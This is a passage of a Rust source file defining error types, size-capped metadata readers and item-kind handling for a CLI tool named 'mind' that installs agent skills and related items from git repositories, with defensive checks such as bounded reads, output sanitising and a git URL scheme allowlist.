//! Structured error types for `mind`.
//!
//! Every fallible operation returns [`Result<T>`], which carries a [`MindError`].
//! We deliberately avoid stringly-typed errors (e.g. `anyhow`) so callers and
//! tests can match on the precise failure and so messages stay consistent.

use std::path::{Path, PathBuf};
use std::process::ExitStatus;
use std::sync::atomic::{AtomicU64, Ordering};

/// The crate-wide result type.
pub type Result<T> = std::result::Result<T, MindError>;

/// Default size cap for a source-controlled metadata file read during
/// discovery: a `mind.toml`, an item's frontmatter block (`SKILL.md`/agent/rule
/// `.md`), or a Claude plugin/marketplace manifest
/// (`.claude-plugin/plugin.json` / `marketplace.json`). DSC-91.
///
/// These are hand-authored text files a maintainer edits directly; the largest
/// legitimate one in this repo's own examples is a few KB. 8 MiB is chosen as a
/// generous ceiling that sits orders of magnitude above any real metadata file
/// while still bounding how much memory a single melded source can force `mind`
/// to allocate while scanning or installing it. This cap covers metadata reads
/// ONLY. Item content text reads have their own fixed limit
/// ([`CONTENT_SIZE_LIMIT`], DSC-125); hashing and copying stay uncapped (see
/// spec/discovery.md DSC-90).
///
/// It is a *default*, not a constant of the format: an operator who has a
/// legitimate metadata file past it raises (or lowers, or removes) the ceiling
/// with `--max-metadata-size`, `MIND_MAX_METADATA_SIZE`, or the
/// `max-metadata-size` config key (DSC-103..106). Only this default changes
/// with the flag; the reader, the refusal, and the bounded-read guarantee are
/// the same either way.
pub const METADATA_SIZE_LIMIT: u64 = 8 * 1024 * 1024;

/// The sentinel [`EFFECTIVE_METADATA_LIMIT`] holds while unresolved. `0` cannot
/// collide with a real limit: every zero-valued spelling of "no ceiling"
/// resolves to [`u64::MAX`] (see [`parse_metadata_size`], DSC-110), never to
/// zero.
const METADATA_LIMIT_UNSET: u64 = 0;

/// The process-wide metadata cap, resolved once at startup from the flag, the
/// environment, and the config file (DSC-104) and read by every metadata read
/// thereafter. Holds [`METADATA_LIMIT_UNSET`] until [`set_metadata_size_limit`]
/// runs, so a library caller that never resolves one (a unit test, the TUI's
/// own entry points) gets [`METADATA_SIZE_LIMIT`].
static EFFECTIVE_METADATA_LIMIT: AtomicU64 = AtomicU64::new(METADATA_LIMIT_UNSET);

/// Install the resolved metadata cap for the rest of the process (DSC-103).
///
/// Called once from `main::run` before any dispatch, so every metadata read in
/// the run sees the same ceiling.
///
/// The `0` mapping here is sentinel protection, NOT the zero-means-unlimited
/// rule: that rule lives in [`parse_metadata_size`] alone (DSC-110), which
/// never hands this function a zero. [`METADATA_LIMIT_UNSET`] IS zero, so a
/// caller passing a literal `0` (only reachable by calling this function
/// directly, not through a parsed cap) would otherwise re-arm the sentinel and
/// silently restore the default rather than setting anything.
pub fn set_metadata_size_limit(limit: u64) {
    let limit = if limit == METADATA_LIMIT_UNSET {
        u64::MAX
    } else {
        limit
    };
    EFFECTIVE_METADATA_LIMIT.store(limit, Ordering::Relaxed);
}

/// The metadata cap in effect: whatever [`set_metadata_size_limit`] installed,
/// else the [`METADATA_SIZE_LIMIT`] default.
pub fn metadata_size_limit() -> u64 {
    match EFFECTIVE_METADATA_LIMIT.load(Ordering::Relaxed) {
        METADATA_LIMIT_UNSET => METADATA_SIZE_LIMIT,
        limit => limit,
    }
}

/// Parse a metadata size cap as written on the command line, in the
/// environment, or in `config.toml` (DSC-105).
///
/// Accepts a bare byte count (`16777216`), a binary-suffixed size (`16MiB`,
/// and the bare `16M`/`16K`/`16G` spellings, which are binary), a
/// decimal-suffixed size (`16MB` = 16_000_000), an explicit `512B`, `unlimited`
/// or `none`, or ANY zero-valued size (`0`, `00`, `0B`, `0MiB`, ...) for no
/// ceiling at all. Case and internal whitespace are not significant. A fraction
/// (`1.5MiB`) is refused rather than rounded, so a value that cannot be
/// represented exactly is never silently changed.
///
/// spec: DSC-110 -- zero means "unlimited" HERE, once, for every spelling of
/// it. A cap of literally zero bytes would refuse every metadata file including
/// the source's own `mind.toml`, so no operator can mean it; reading only the
/// bare `0` that way and letting `0B`/`0MiB` through as a real zero split the
/// rule between this parser and whoever installed the result, so a library
/// caller and the CLI disagreed on what `0B` meant. Every origin (flag,
/// environment, config key) resolves through this one function, so folding the
/// rule in here is what makes them agree.
///
/// Returns the byte count, with "no ceiling" as [`u64::MAX`]. The error is a
/// bare message: the caller knows which of the three origins it came from and
/// wraps it in [`MindError::BadMetadataSize`] accordingly.
pub fn parse_metadata_size(raw: &str) -> std::result::Result<u64, String> {
    let cleaned: String = raw
        .chars()
        .filter(|c| !c.is_whitespace())
        .collect::<String>()
        .to_ascii_lowercase();
    if cleaned.is_empty() {
        return Err("the value is empty".to_string());
    }
    if matches!(cleaned.as_str(), "unlimited" | "none") {
        return Ok(u64::MAX);
    }

    let digits_end = cleaned
        .find(|c: char| !c.is_ascii_digit())
        .unwrap_or(cleaned.len());
    let (digits, suffix) = cleaned.split_at(digits_end);
    if digits.is_empty() {
        return Err(format!("'{raw}' does not start with a number"));
    }
    // A fractional size stops the digit scan at the `.`, leaving a suffix like
    // `.5mib` that is not a unit at all. Naming it as an unknown unit sent the
    // operator looking for a unit they never wrote, so say what is actually
    // wrong.
    if suffix.starts_with('.') {
        return Err(format!(
            "'{raw}' is a fractional size, which is not accepted (write a whole number of a \
             smaller unit instead, e.g. 1536KiB rather than 1.5MiB)"
        ));
    }
    let multiplier: u64 = match suffix {
        "" | "b" => 1,
        "k" | "kib" => 1024,
        "kb" => 1_000,
        "m" | "mib" => 1024 * 1024,
        "mb" => 1_000_000,
        "g" | "gib" => 1024 * 1024 * 1024,
        "gb" => 1_000_000_000,
        other => {
            return Err(format!(
                "'{other}' is not a known size unit (use B, KiB/KB, MiB/MB, GiB/GB, or no unit \
                 for bytes)"
            ));
        }
    };
    let count: u64 = digits
        .parse()
        .map_err(|_| format!("'{digits}' is not a whole number of units"))?;
    // spec: DSC-110 -- every zero-valued spelling, with or without a unit, is
    // "no ceiling", exactly as the bare `0` and the words are.
    if count == 0 {
        return Ok(u64::MAX);
    }
    count
        .checked_mul(multiplier)
        .ok_or_else(|| format!("'{raw}' overflows a 64-bit byte count"))
}

/// Render a byte count the way [`MindError::MetadataTooLarge`] and
/// `config show` report it: the largest binary unit that divides it exactly, so
/// the 8 MiB default reads as `8 MiB` and a 1500-byte cap reads as `1500 bytes`
/// rather than `0 MiB`.
pub fn format_metadata_size(bytes: u64) -> String {
    if bytes == u64::MAX {
        return "unlimited".to_string();
    }
    for (unit, scale) in [
        ("GiB", 1024 * 1024 * 1024),
        ("MiB", 1024 * 1024),
        ("KiB", 1024u64),
    ] {
        if bytes >= scale && bytes.is_multiple_of(scale) {
            return format!("{} {unit}", bytes / scale);
        }
    }
    format!("{bytes} bytes")
}

/// Read `path` into a `String`, refusing (with [`MindError::MetadataTooLarge`])
/// a file above the cap in effect ([`metadata_size_limit`]) -- WITHOUT first
/// allocating the whole file. Reads at most `limit + 1` bytes via `Read::take`,
/// so an oversized file's cost is bounded by the cap, not by its actual size.
///
/// Shared by every metadata reader (`mindfile.rs`, `frontmatter.rs`,
/// `plugin_manifest.rs`) so the limit and the error are defined exactly once.
/// A non-UTF-8 file surfaces as a plain [`MindError::Io`] (matching
/// `std::fs::read_to_string`'s behavior); other I/O failures (e.g. not found)
/// also surface as `MindError::Io`, leaving the caller to decide how to treat
/// them (several metadata readers treat a NotFound source as "absent", not an
/// error).
pub fn read_capped_metadata(path: &Path) -> Result<String> {
    read_capped_metadata_with(path, metadata_size_limit())
}

/// [`read_capped_metadata`] against an explicit cap rather than the process
/// one, so a test can exercise the bound without touching global state that
/// every other test in the binary shares.
pub(crate) fn read_capped_metadata_with(path: &Path, limit: u64) -> Result<String> {
    use std::io::Read as _;

    let file = std::fs::File::open(path).map_err(|e| MindError::io(path, e))?;
    let mut buf = Vec::new();
    // saturating: an unlimited cap is u64::MAX, where `+ 1` would wrap to 0 and
    // read nothing at all.
    file.take(limit.saturating_add(1))
        .read_to_end(&mut buf)
        .map_err(|e| MindError::io(path, e))?;
    if buf.len() as u64 > limit {
        return Err(MindError::MetadataTooLarge {
            path: path.to_path_buf(),
            limit,
        });
    }
    String::from_utf8(buf).map_err(|e| {
        MindError::io(
            path,
            std::io::Error::new(std::io::ErrorKind::InvalidData, e),
        )
    })
}

/// The most of one item content file `mind` reads as text (DSC-125). Fixed, not
/// the metadata knob (DSC-103): a lowered metadata cap must not hide a
/// workflow's `{{ns:}}` edge, and 16 MiB is far above any real skill file.
pub const CONTENT_SIZE_LIMIT: u64 = 16 * 1024 * 1024;

/// Read an item's own content file as text, at most [`CONTENT_SIZE_LIMIT`].
///
/// `read_to_string` allocates the file's whole size, and a git repo packs a
/// multi-GB file of repeated bytes into a few MB, so a scan, expansion, or
/// review of a hostile source could exhaust memory. An oversized file, like a
/// non-UTF-8 one, is an `Err` the caller skips as "not text mind reads".
pub fn read_text_capped(path: &Path) -> std::io::Result<String> {
    read_text_capped_with(path, CONTENT_SIZE_LIMIT)
}

pub(crate) fn read_text_capped_with(path: &Path, limit: u64) -> std::io::Result<String> {
    use std::io::Read as _;

    let mut buf = Vec::new();
    std::fs::File::open(path)?
        .take(limit.saturating_add(1))
        .read_to_end(&mut buf)?;
    if buf.len() as u64 > limit {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "file exceeds the size cap",
        ));
    }
    String::from_utf8(buf).map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))
}

/// The item kinds `mind` knows how to install.
///
/// Serialized as its lowercase name (`"agent"`, ...), the same spelling
/// [`ItemKind::parse`] accepts, so a persisted `item_kind` (STO-81) reads the
/// same as the `--kind` flag and the `kind =` key that set it.
#[derive(
    Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, serde::Serialize, serde::Deserialize,
)]
#[serde(rename_all = "lowercase")]
pub enum ItemKind {
    Skill,
    Agent,
    Rule,
    /// A harness slash command: a markdown file the harness offers as
    /// `/<name>` (commands.md CMD-1). An ordinary linked kind, shaped like an
    /// agent or rule: one file, named by its stem.
    Command,
    /// A harness workflow: a JavaScript file the harness loads from
    /// `workflows/` and offers to its `Workflow` tool (workflows.md WF-1). An
    /// ordinary linked kind, shaped like an agent or a command -- one file,
    /// named by its stem -- but with a `.js` extension rather than `.md`.
    Workflow,
    /// Helper tooling (scripts or a compiled binary) other items reference. A
    /// tool installs to the store but is not linked into an agent home by
    /// default: the harness does not discover it; items reach it by path token.
    Tool,
    /// A file or directory other items read (resources.md RES-1). Store-only
    /// like a tool, reached by `{{resources:name}}`, never linked.
    Resource,
}

impl ItemKind {
    pub fn as_str(self) -> &'static str {
        match self {
            ItemKind::Skill => "skill",
            ItemKind::Agent => "agent",
            ItemKind::Rule => "rule",
            ItemKind::Command => "command",
            ItemKind::Workflow => "workflow",
            ItemKind::Tool => "tool",
            ItemKind::Resource => "resource",
        }
    }

    /// Parse a kind from its lowercase string form.
    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "skill" => Some(ItemKind::Skill),
            "agent" => Some(ItemKind::Agent),
            "rule" => Some(ItemKind::Rule),
            "command" => Some(ItemKind::Command),
            "workflow" => Some(ItemKind::Workflow),
            "tool" => Some(ItemKind::Tool),
            "resource" => Some(ItemKind::Resource),
            _ => None,
        }
    }

    /// The plural directory name for this kind, used by the source-repo
    /// convention layout, the `~/.claude` link layout, and `~/.mind/store`
    /// (`skills`/`agents`/`rules`/`commands`/`tools`). The single source of truth for the
    /// kind-to-directory mapping; `from_dir` is its inverse.
    pub fn dir(self) -> &'static str {
        match self {
            ItemKind::Skill => "skills",
            ItemKind::Agent => "agents",
            ItemKind::Rule => "rules",
            ItemKind::Command => "commands",
            ItemKind::Workflow => "workflows",
            ItemKind::Tool => "tools",
            ItemKind::Resource => "resources",
        }
    }

    /// The kind for a plural directory name, the inverse of [`dir`](Self::dir).
    pub fn from_dir(s: &str) -> Option<Self> {
        match s {
            "skills" => Some(ItemKind::Skill),
            "agents" => Some(ItemKind::Agent),
            "rules" => Some(ItemKind::Rule),
            "commands" => Some(ItemKind::Command),
            "workflows" => Some(ItemKind::Workflow),
            "tools" => Some(ItemKind::Tool),
            "resources" => Some(ItemKind::Resource),
            _ => None,
        }
    }

    /// The kinds linked into an agent home: every kind except `Tool` and
    /// `Resource`, which are store-only and reached by reference (tooling.md
    /// TOOL-3, resources.md RES-6). Also the "all
    /// kinds" default for a lobe with no `kinds` filter (HARN-1).
    pub const LINKABLE: [ItemKind; 5] = [
        ItemKind::Skill,
        ItemKind::Agent,
        ItemKind::Rule,
        ItemKind::Command,
        ItemKind::Workflow,
    ];

    /// Every kind, in declaration order. The one list the user-facing kind
    /// wording is built from (NS-25), so a new variant shows up in messages.
    pub const ALL: [ItemKind; 7] = [
        ItemKind::Skill,
        ItemKind::Agent,
        ItemKind::Rule,
        ItemKind::Command,
        ItemKind::Workflow,
        ItemKind::Tool,
        ItemKind::Resource,
    ];

    /// "skill, agent, rule, command, workflow, tool, resource".
    pub fn word_list() -> String {
        Self::ALL
            .iter()
            .map(|k| k.as_str())
            .collect::<Vec<_>>()
            .join(", ")
    }

    /// "'skill:name', 'agent:name', ..." for every kind.
    pub fn ref_forms() -> String {
        Self::ALL
            .iter()
            .map(|k| format!("'{}:name'", k.as_str()))
            .collect::<Vec<_>>()
            .join(", ")
    }

    /// Parse a list of kind strings into [`ItemKind`]s, rejecting any unknown
    /// string with [`MindError::UnknownKind`]. Used by the config `kinds` filter
    /// (HARN-1) and the harness presets (HARN-4).
    pub fn parse_kinds(strs: &[String]) -> Result<Vec<ItemKind>> {
        strs.iter()
            .map(|s| ItemKind::parse(s).ok_or_else(|| MindError::UnknownKind { kind: s.clone() }))
            .collect()
    }
}

impl std::fmt::Display for ItemKind {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.as_str())
    }
}

/// Why a path-reference token or `requires` entry failed to resolve, so a
/// [`MindError::BadReference`] (and the `review` `bad-reference` finding) can name
/// the specific cause instead of one blanket message. The causes read very
/// differently to a maintainer -- a genuine typo/miss, a real tool whose
/// entrypoint just did not ship, a name that is ambiguous across kinds, a
/// forbidden cross-source ref, or a malformed ref -- and conflating them sends a
/// debugging session down the wrong trail (tooling.md TOOL-17/TOOL-18,
/// dependencies.md DEP-7).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BadRefReason {
    /// The referent names no matching sibling item (a plain miss).
    NoMatch,
    /// A `{{tools:name}}` referent names a real sibling tool, but that tool has
    /// no resolvable entrypoint (`bin`): no `TOOL.md`/`mind.toml` `bin` and no
    /// convention entrypoint file present in the source (tooling.md TOOL-5).
    ToolNoBin,
    /// The referent (a bare `{{path:name}}` or a bare `requires` name) matches
    /// more than one sibling across kinds and carries no `kind:` qualifier to
    /// disambiguate (tooling.md TOOL-18, dependencies.md DEP-7).
    AmbiguousKind,
    /// A `requires` entry is source-qualified (`owner/repo#name`); `requires` is
    /// intra-source only and never crosses sources (dependencies.md DEP-5/DEP-7).
    CrossSource,
    /// A `requires` entry is not a parseable item ref at all (dependencies.md
    /// DEP-7).
    InvalidRef,
}

impl std::fmt::Display for BadRefReason {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            BadRefReason::NoMatch => f.write_str("does not match any item"),
            BadRefReason::ToolNoBin => {
                f.write_str("names a tool with no resolvable entrypoint (bin)")
            }
            BadRefReason::AmbiguousKind => {
                f.write_str("is ambiguous across kinds; add a kind qualifier")
            }
            BadRefReason::CrossSource => {
                f.write_str("crosses sources; a requires entry is intra-source only")
            }
            BadRefReason::InvalidRef => f.write_str("is not a valid item ref"),
        }
    }
}

/// Format a conflicts list for display in error messages.
///
/// Each tuple is `(kind, effective_name, existing_source)`. Used by the
/// [`MindError::SkillCollision`] `#[error(...)]` format string.
fn format_conflicts(conflicts: &[(String, String, String)]) -> String {
    conflicts
        .iter()
        .map(|(k, n, s)| format!("  {k}:{n} (already installed from '{s}')"))
        .collect::<Vec<_>>()
        .join("\n")
}

/// All the ways a `mind` operation can fail.
#[derive(Debug, thiserror::Error)]
pub enum MindError {
    #[error("could not locate the home directory")]
    HomeDirNotFound,

    #[error("I/O error at '{path}': {source}")]
    Io {
        path: PathBuf,
        #[source]
        source: std::io::Error,
    },

    #[error("failed to (de)serialize {what}: {source}")]
    Json {
        what: String,
        #[source]
        source: serde_json::Error,
    },

    /// A `mind.toml` that does not parse. `msg` is the `toml` crate's rendered
    /// error, already sanitized where it is composed (mindfile.rs): that text
    /// quotes the offending input line verbatim, and a raw ESC byte in a TOML
    /// file is itself a parse error, so the snippet is a source-controlled
    /// string that reaches the terminal (DSC-95). Carrying a `String` rather
    /// than the `toml::de::Error` is what makes that sanitizing possible.
    #[error("invalid mind.toml at {path}: {msg}")]
    Toml { path: PathBuf, msg: String },

    #[error("invalid config at {path}: {msg}")]
    ConfigToml { path: PathBuf, msg: String },

    #[error("failed to write {path}: {source}")]
    TomlWrite {
        path: PathBuf,
        #[source]
        source: toml::ser::Error,
    },

    // Names the next command, mirroring `ItemNotFound`'s house style (CLI-179).
    #[error(
        "'{path}' is not a configured agent home (lobe); run `mind config lobes list` to see configured lobes"
    )]
    UnknownLobe { path: String },

    #[error(
        "'{kind}' is not a valid item kind (expected one of: skill, agent, rule, command, tool)"
    )]
    UnknownKind { kind: String },

    #[error(
        "'{name}' is not a known lobe preset (expected one of: {})",
        crate::paths::preset_names()
    )]
    UnknownPreset { name: String },

    /// A requested mind home is not allowed (HOME-4, HOME-5, HOME-17).
    #[error(
        "mind home '{}' ({origin}) is not allowed: {why}",
        crate::sanitize::strip_ansi(home)
    )]
    HomeNotAllowed {
        home: String,
        origin: String,
        why: String,
    },

    /// A source lobe (`[source] lobe`, `meld --lobe`) is not allowed (LOBE-2):
    /// with extra mind homes set it is under none of them, or in any case it
    /// is a mind home itself or under its `store`, `sources`, or `.tmp`.
    #[error(
        "lobe '{}' ({origin}) is not allowed: {why}",
        crate::sanitize::strip_ansi(lobe)
    )]
    LobeNotAllowed {
        lobe: String,
        origin: String,
        why: String,
    },

    /// `meld --home` would move a source into a home whose own `sources.json`
    /// already lists a copy of it (HOME-3, HOME-8).
    #[error(
        "source '{}' already has a shadowed copy in mind home {home}; `unmeld` this one to use that copy instead",
        crate::sanitize::strip_ansi(name)
    )]
    SourceInOtherHome { name: String, home: String },

    /// A home move would reinstall an item with a build hook where the hook
    /// cannot run, leaving it unbuilt (HOME-16).
    #[error(
        "moving '{}' would rebuild {item} without its build hook (nothing to ask in a non-interactive run); run it from a terminal, or pass --accept-hooks=build",
        crate::sanitize::strip_ansi(name)
    )]
    MoveNeedsBuild { name: String, item: String },

    #[error("`config lobes add` needs a path or `--preset <name>`")]
    LobeTargetRequired,

    /// A path could not be created because one of its components is a symlink
    /// whose target does not exist. `create_dir_all` reports this as a bare
    /// `File exists` (the link itself exists), which does not point at the real
    /// cause, so name the broken link and its target instead.
    #[error(
        "cannot create {path}: '{link}' is a symlink pointing at '{target}', which does not exist; \
         fix or remove the broken link (if it is a configured agent home, see `mind config lobes list`)"
    )]
    BrokenSymlinkPath {
        path: PathBuf,
        link: PathBuf,
        target: PathBuf,
    },

    #[error("mind.toml at {path}: {msg}")]
    MindToml { path: PathBuf, msg: String },

    /// A non-`mind.toml` source manifest (a Claude `plugin.json` /
    /// `marketplace.json`) that is malformed or schema-invalid. Kept distinct from
    /// [`MindError::MindToml`] so the message names the actual file rather than
    /// mislabeling a JSON manifest as "mind.toml at ..."; `{path}` and the caller's
    /// `{msg}` (which already names the file kind) carry the specifics.
    #[error("{path}: {msg}")]
    Manifest { path: PathBuf, msg: String },

    /// DSC-91: a hand-authored source-controlled metadata file (`mind.toml`, an
    /// item's frontmatter block, or a Claude plugin/marketplace manifest)
    /// exceeded the cap in effect ([`metadata_size_limit`]). Refused before the
    /// whole file is read into memory (see [`read_capped_metadata`]).
    #[error(
        "'{path}' exceeds the {} size cap for a hand-authored metadata file (mind.toml, an \
         item's frontmatter, or a plugin/marketplace manifest); trim the file, move large \
         content out of it, or raise the cap with --max-metadata-size",
        format_metadata_size(*limit)
    )]
    MetadataTooLarge { path: PathBuf, limit: u64 },

    /// DSC-105: a metadata size cap that is not a size. `origin` names where the
    /// value came from (the flag, the environment variable, or the config key)
    /// so the operator knows which of the three to edit, since the resolution
    /// order (DSC-104) means the one they just typed is not always the one in
    /// effect.
    #[error(
        "invalid metadata size cap from {origin}: {msg} (expected a byte count like 16777216, a \
         suffixed size like 32MiB, or 'unlimited')"
    )]
    BadMetadataSize { origin: String, msg: String },

    /// CLI-215: this message previously omitted the local-path forms
    /// `parse_spec` has always accepted (a bare `/abs/path`, `./rel/path`,
    /// `../rel/path`, or `file:///abs/path`), even though `mind review --help`
    /// documents them as a valid `<target>`. Naming them here closes that gap.
    #[error(
        "'{spec}' is not a valid repo spec (expected 'owner/repo', a github shorthand, a git URL, \
         or a local path: '/abs/path', './rel/path', '../rel/path', or 'file:///abs/path')"
    )]
    InvalidRepoSpec { spec: String },

    /// CLI-204: a repo spec that parses structurally but whose `host`, `owner`,
    /// or `repo` part is not a single safe path component. Those three parts are
    /// both the source's identity segments and its clone-path components, so a
    /// part carrying `/`, `..`, or a control character would break identity
    /// segmentation (and therefore allowlist matching, POL-67) and escape the
    /// sources tree. Kept distinct from [`MindError::InvalidRepoSpec`] so the
    /// message names the offending part rather than the whole spec.
    #[error(
        "'{spec}' is not a usable repo spec: its {part} part '{value}' {reason}; each of host, owner, and repo must be a single path component"
    )]
    UnsafeRepoSpec {
        spec: String,
        part: &'static str,
        value: String,
        reason: &'static str,
    },

    /// CLI-265: a URL repo spec whose scheme is not one of git's built-in
    /// network transports. git treats `<helper>::<address>` as a remote helper
    /// invocation (and `ext::` runs a shell command), so mind refuses any other
    /// scheme before it reaches `git clone`.
    #[error(
        "'{spec}' is not a usable repo spec: scheme '{scheme}' is not one of https, http, ssh, git, git+ssh, ssh+git"
    )]
    UnsupportedRepoScheme { spec: String, scheme: String },

    /// LNK-1/LNK-2: a URL that carries a `tree`/`blob` link marker (so it is
    /// unambiguously an attempted item link, not a plain repo spec) but whose
    /// tail fails to parse as one. Kept distinct from [`MindError::InvalidRepoSpec`]
    /// so the message names the link shapes instead of telling a user who
    /// pasted a real forge URL that it is not a valid URL at all (`reason`
    /// carries the specific defect: missing ref, missing item path, a `blob`
    /// link not ending in `.md`, or an unsafe path/ref value).
    #[error(
        "'{url}' is not a valid item-link URL ({reason}); expected '<repo-url>/tree/<ref>/<skill-dir>', '<repo-url>/blob/<ref>/<skill-dir>/SKILL.md', or '<repo-url>/blob/<ref>/<file>.md' for a single agent, rule, or command (GitLab's '/-/tree/' and '/-/blob/' forms also work)"
    )]
    BadItemLink { url: String, reason: String },

    #[error(
        "'{name}' is not a valid item ref (expected 'name', {forms}, or 'owner/repo#name')",
        forms = ItemKind::ref_forms()
    )]
    InvalidItemRef { name: String },

    #[error(
        "'{prefix}' cannot be used as a namespace prefix: it is a reserved word (an item kind: {words}; or a word mind reserves for a future kind), which would make a prefixed name indistinguishable from a kind-qualified ref",
        words = ItemKind::word_list()
    )]
    ReservedPrefix { prefix: String },

    /// DSC-112: the same refusal, but for a source that is ALREADY melded --
    /// registered (and possibly installed from) before the word its
    /// `[source].prefix` names became reserved. `ReservedPrefix`'s wording is
    /// written for a meld that has not happened yet ("cannot be used as a
    /// namespace prefix"), so an existing user meets it on every scanning verb
    /// with no stated way out: the value is in the SOURCE's `mind.toml`, so
    /// nothing they can pass on the command line changes it. This variant names
    /// the source and the one command that ends the condition.
    #[error(
        "melded source '{source_name}': its mind.toml declares the namespace prefix '{prefix}', \
         which mind reserves as an item-kind word (a prefixed name would be indistinguishable \
         from a kind-qualified ref like '{prefix}:<name>'); the prefix is the source's own \
         declaration, so --namespace cannot override the refusal -- run `mind unmeld \
         {source_name}` to drop the source, then re-meld it once its author renames the prefix"
    )]
    MeldedSourceReservedPrefix { source_name: String, prefix: String },

    /// NS-28/NS-72: prefix contains a path-unsafe character or structure. A
    /// melded repo's `[source].prefix` reaches this variant, so the offending
    /// value is sanitized before display (`unsafe_prefix_message`) rather than
    /// interpolated raw: otherwise a hostile source's rejected prefix (e.g. one
    /// carrying a bidi override) would still write its raw payload to the
    /// terminal via the rejection message itself.
    #[error("{}", unsafe_prefix_message(prefix))]
    UnsafePrefix { prefix: String },

    #[error(
        "cannot change the namespace of source '{src_name}': the following items are installed ({items}); run `mind forget <item>` for each before changing the namespace",
        items = items.join(", ")
    )]
    NamespaceLocked {
        src_name: String,
        items: Vec<String>,
    },

    #[error("source '{name}' is already melded (from {url})")]
    SourceExists { name: String, url: String },

    /// Names the next command, mirroring `ItemNotFound`'s house style
    /// (CLI-179). Reachable both from an exact-name source lookup and from a
    /// glob selector (`mind sync 'acme/*'`) that matched nothing. The old
    /// wording ("no source named '{name}' is melded") asserted something was
    /// literally *named* the given string, which is false for a selector and
    /// invites the reader to conclude glob selectors are not supported rather
    /// than that the pattern matched nothing. "no melded source matches"
    /// covers both readings without lying about either: an exact name that is
    /// melded trivially "matches" itself, and a selector that matched nothing
    /// is described accurately.
    #[error(
        "no melded source matches '{name}'; run `mind recall --sources` to list melded sources"
    )]
    SourceNotFound { name: String },

    /// CUR-16: `curate --adopt <identity>` given an identity that is not, right
    /// now, an unowned source exactly one registered curator lists and whose
    /// claim resolves to the registered upstream. `reason` names which
    /// condition failed: not registered, not listed by any curator, already
    /// owned, claimed by more than one curator (the CUR-20 ambiguity, which
    /// names the claimants), or claimed via a spec that resolves to a
    /// different upstream than the source is registered from (the CUR-20
    /// verification, which names both).
    #[error("'{name}' cannot be adopted: {reason}")]
    NotAnAdoptCandidate { name: String, reason: String },

    #[error("'{pattern}' is not a valid glob selector: {source}")]
    InvalidPattern {
        pattern: String,
        #[source]
        source: glob::PatternError,
    },

    #[error("'{query}' matches multiple sources: {}; use the full owner/repo", candidates.join(", "))]
    AmbiguousSource {
        query: String,
        candidates: Vec<String>,
    },

    // spec: CLI-179
    #[error("{}", item_not_found_message(query, *sources))]
    ItemNotFound { query: String, sources: usize },

    #[error("'{query}' is ambiguous; matches: {}", candidates.join(", "))]
    AmbiguousItem {
        query: String,
        candidates: Vec<String>,
    },

    /// LIFE-46: an `upgrade` rename would collide at its target key, either
    /// with a DIFFERENT item that already occupies that key in the manifest,
    /// or with another pending rename in the same upgrade batch that
    /// converges on the same key. Distinct from [`MindError::AmbiguousItem`]:
    /// that variant renders as a "query" with a candidate list, which reads as
    /// something the user typed and searched for -- not as a conflict `mind
    /// upgrade` (no query involved) discovered on its own -- and it carries no
    /// remedy. This variant instead names the two colliding occupants plainly
    /// and states both real remedies: forget the item occupying `key`, or
    /// re-namespace the incoming source so its effective name no longer
    /// collides. See [`upgrade_rename_collision_message`] for the CLI-225
    /// shell-quoting this message applies to `key` inside the runnable
    /// `mind forget` remedy.
    #[error(
        "{}",
        upgrade_rename_collision_message(key, existing_source, incoming, incoming_source)
    )]
    UpgradeRenameCollision {
        /// The colliding target key (`kind:name`, `InstalledItem::key` form).
        key: String,
        /// The source of the item currently occupying `key` (either a
        /// pre-existing manifest entry, or the first pending rename in the
        /// same batch to claim it).
        existing_source: String,
        /// The (pre-rename) key of the item whose rename would also target
        /// `key`.
        incoming: String,
        /// The source of the incoming (renaming) item.
        incoming_source: String,
    },

    /// DSC-95 sanitizes the *display* of an installed name while keeping the
    /// raw name as identity, so `recall` can show `skill:review` (sanitized)
    /// while `forget skill:review` (the sanitized text, typed back) fails with
    /// "not installed" -- an unfalsifiable-looking contradiction unless the
    /// message itself explains why. See `not_installed_message`.
    #[error("{}", not_installed_message(name))]
    NotInstalled { name: String },

    #[error("sync failed for {failed} of {total} source(s); see the messages above")]
    SyncFailed { failed: usize, total: usize },

    /// A meld declined over `min-mind-version` (DSC-116): the user said no at
    /// the prompt, or there was no terminal to ask on and no `--yes`.
    #[error(
        "source '{source_name}' requires mind >= {required}, but this is mind {running}; run `mind evolve` to update, or pass --yes to meld it anyway"
    )]
    IncompatibleVersion {
        source_name: String,
        required: String,
        running: String,
    },

    /// A `mind.toml` this binary cannot parse that declares a newer
    /// `min-mind-version` (DSC-117): the parse error is likely a key added
    /// after this release.
    #[error(
        "mind.toml at {path} requires mind >= {required} and cannot be read by mind {running} ({msg}); run `mind evolve` to update"
    )]
    MindTomlTooNew {
        path: PathBuf,
        required: String,
        running: String,
        msg: String,
    },

    #[error(
        "'{path}' already exists and is not managed by mind; remove it (or `mind forget` the item) before installing, or re-run with `--force` to overwrite"
    )]
    LinkOccupied { path: String },

    #[error("{item}: reference {referent} {reason} in source '{in_source}'")]
    BadReference {
        item: String,
        /// The offending token as written, e.g. `{{ns:foo}}` or `{{tools:bar}}`.
        referent: String,
        /// Why it did not resolve, so the message names the specific cause
        /// (TOOL-17). A `NoMatch` keeps the historical "does not match any item"
        /// wording.
        reason: BadRefReason,
        in_source: String,
    },

    #[error("git {} failed for {url}{}: {}",
        args.join(" "),
        status_suffix(*status),
        if stderr.is_empty() { "<no stderr>" } else { stderr })]
    Git {
        url: String,
        args: Vec<String>,
        status: Option<ExitStatus>,
        stderr: String,
    },

    // `source` is reserved by thiserror (it auto-treats a field named `source` as
    // the error source, which must impl `Error`); use `super_source` instead.
    #[error(
        "melding '{super_source}' produced no discoverable items: it has no items of its own and every nested source failed to register"
    )]
    CuratorAllNestedFailed { super_source: String },

    #[error("git executable not found on PATH; install git to meld and sync sources")]
    GitNotFound,

    #[error("conflicting pin flags: {first} and {second} cannot both be given; supply at most one")]
    ConflictingPin { first: String, second: String },

    #[error(
        "invalid --pin value '{value}': expected HEAD, a ref (tag/sha/branch), 'branch=<name>', 'tag=<name>', or 'version=<range>' (^1.2, 1.2, =1.2.3)"
    )]
    BadPinSpec { value: String },

